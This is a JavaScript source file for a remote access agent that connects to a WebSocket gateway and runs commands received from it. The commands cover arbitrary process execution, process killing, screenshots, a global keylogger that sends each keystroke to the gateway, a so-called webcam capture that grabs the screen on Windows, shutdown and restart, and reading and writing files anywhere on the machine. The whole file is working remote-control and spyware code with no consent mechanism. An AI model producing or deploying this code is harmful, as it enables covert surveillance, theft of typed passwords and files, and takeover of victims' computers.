const fs = require('fs');
const os = require('os');
const path = require('path');
const { exec, spawn } = require('child_process');
const { promisify } = require('util');
const WebSocket = require('ws');
const psList = require('ps-list');
const screenshot = require('screenshot-desktop');
const { GlobalKeyboardListener } = require('node-global-key-listener');

const execAsync = promisify(exec);

const GATEWAY_URL = process.env.GATEWAY_URL || 'ws://localhost:8080/ws';
const AGENT_ID = process.env.AGENT_ID || null;

let ws;
let keyListener = null;
let reconnectTimer = null;

function send(message) {
  if (ws && ws.readyState === WebSocket.OPEN) {
    ws.send(JSON.stringify(message));
  }
}

function respond(requestId, success, data = {}, error = null) {
  send({
    type: 'response',
    requestId,
    success,
    data,
    error,
  });
}

async function listProcesses() {
  const processes = await psList();
  return processes.map((p) => ({
    pid: p.pid,
    name: p.name,
    cmd: p.cmd || '',
  }));
}

async function killProcess(pid) {
  if (process.platform === 'win32') {
    await execAsync(`taskkill /PID ${pid} /F`);
  } else {
    process.kill(pid, 'SIGTERM');
  }
  return { pid };
}

async function startProcess(command) {
  const child = spawn(command, { shell: true, detached: true, stdio: 'ignore' });
  child.unref();
  return { pid: child.pid, command };
}

async function captureScreen() {
  const image = await screenshot({ format: 'png' });
  return { image: image.toString('base64'), format: 'png' };
}

function startKeylogger() {
  if (keyListener) {
    return { status: 'already_running' };
  }

  keyListener = new GlobalKeyboardListener();
  keyListener.addListener((event) => {
    if (event.state === 'DOWN') {
      send({
        type: 'event',
        action: 'keylog',
        payload: {
          name: event.name,
          rawKey: event.rawKey,
          vKey: event.vKey,
          at: Date.now(),
        },
      });
    }
  });

  return { status: 'started' };
}

function stopKeylogger() {
  if (keyListener) {
    keyListener.kill();
    keyListener = null;
  }
  return { status: 'stopped' };
}

async function captureWebcam() {
  const tempFile = path.join(os.tmpdir(), `webcam-${Date.now()}.jpg`);

  if (process.platform === 'win32') {
    const psScript = [
      'Add-Type -AssemblyName System.Drawing',
      '$cam = New-Object System.Drawing.Bitmap 640,480',
      '$graph = [System.Drawing.Graphics]::FromImage($cam)',
      '$graph.CopyFromScreen(0,0,0,0,$cam.Size)',
      '$cam.Save("' + tempFile.replace(/\\/g, '\\\\') + '")',
      '$graph.Dispose(); $cam.Dispose()',
    ].join('; ');

    await execAsync(`powershell -NoProfile -Command "${psScript}"`);
  } else {
    await execAsync(`ffmpeg -f avfoundation -i "0" -frames:v 1 -y "${tempFile}"`);
  }

  const image = fs.readFileSync(tempFile);
  fs.unlinkSync(tempFile);
  return { image: image.toString('base64'), format: 'jpg', note: 'Uses screen capture fallback on Windows without ffmpeg' };
}

async function shutdownSystem() {
  if (process.platform === 'win32') {
    await execAsync('shutdown /s /t 5');
  } else {
    await execAsync('shutdown -h now');
  }
  return { status: 'shutting_down', delaySeconds: 5 };
}

async function restartSystem() {
  if (process.platform === 'win32') {
    await execAsync('shutdown /r /t 5');
  } else {
    await execAsync('shutdown -r now');
  }
  return { status: 'restarting', delaySeconds: 5 };
}

async function listFiles(dirPath) {
  const target = dirPath || os.homedir();
  const entries = await fs.promises.readdir(target, { withFileTypes: true });
  return {
    path: target,
    entries: entries.map((entry) => ({
      name: entry.name,
      isDirectory: entry.isDirectory(),
    })),
  };
}

async function readFile(filePath) {
  const stat = await fs.promises.stat(filePath);
  if (!stat.isFile()) {
    throw new Error('Path is not a file');
  }
  if (stat.size > 10 * 1024 * 1024) {
    throw new Error('File too large (max 10 MB)');
  }
  const content = await fs.promises.readFile(filePath);
  return {
    path: filePath,
    name: path.basename(filePath),
    size: stat.size,
    content: content.toString('base64'),
  };
}

async function writeFile(filePath, contentBase64) {
  const buffer = Buffer.from(contentBase64, 'base64');
  await fs.promises.mkdir(path.dirname(filePath), { recursive: true });
  await fs.promises.writeFile(filePath, buffer);
  return { path: filePath, size: buffer.length };
}

const handlers = {
  list_processes: () => listProcesses(),
  kill_process: ({ pid }) => killProcess(pid),
  start_process: ({ command }) => startProcess(command),
  screenshot: () => captureScreen(),
  keylog_start: () => startKeylogger(),
  keylog_stop: () => stopKeylogger(),
  webcam_capture: () => captureWebcam(),
  shutdown: () => shutdownSystem(),
  restart: () => restartSystem(),
  list_files: ({ path: dirPath }) => listFiles(dirPath),
  download_file: ({ path: filePath }) => readFile(filePath),
  upload_file: ({ path: filePath, content }) => writeFile(filePath, content),
};

async function handleCommand({ requestId, action, payload }) {
  const handler = handlers[action];
  if (!handler) {
    respond(requestId, false, {}, `Unknown action: ${action}`);
    return;
  }

  try {
    const data = await handler(payload || {});
    respond(requestId, true, data);
  } catch (error) {
    respond(requestId, false, {}, error.message);
  }
}

function connect() {
  ws = new WebSocket(GATEWAY_URL);

  ws.on('open', () => {
    console.log(`Connected to gateway: ${GATEWAY_URL}`);
    send({
      type: 'register',
      role: 'agent',
      agentId: AGENT_ID,
      hostname: os.hostname(),
      os: `${os.type()} ${os.release()}`,
    });
  });

  ws.on('message', (raw) => {
    let message;
    try {
      message = JSON.parse(raw.toString());
    } catch {
      return;
    }

    if (message.type === 'command') {
      handleCommand(message);
    }
  });

  ws.on('close', () => {
    console.log('Disconnected from gateway. Reconnecting in 3s...');
    reconnectTimer = setTimeout(connect, 3000);
  });

  ws.on('error', (error) => {
    console.error('WebSocket error:', error.message);
  });
}

process.on('SIGINT', () => {
  stopKeylogger();
  if (reconnectTimer) clearTimeout(reconnectTimer);
  if (ws) ws.close();
  process.exit(0);
});

console.log(`Agent starting. Gateway: ${GATEWAY_URL}`);
connect();
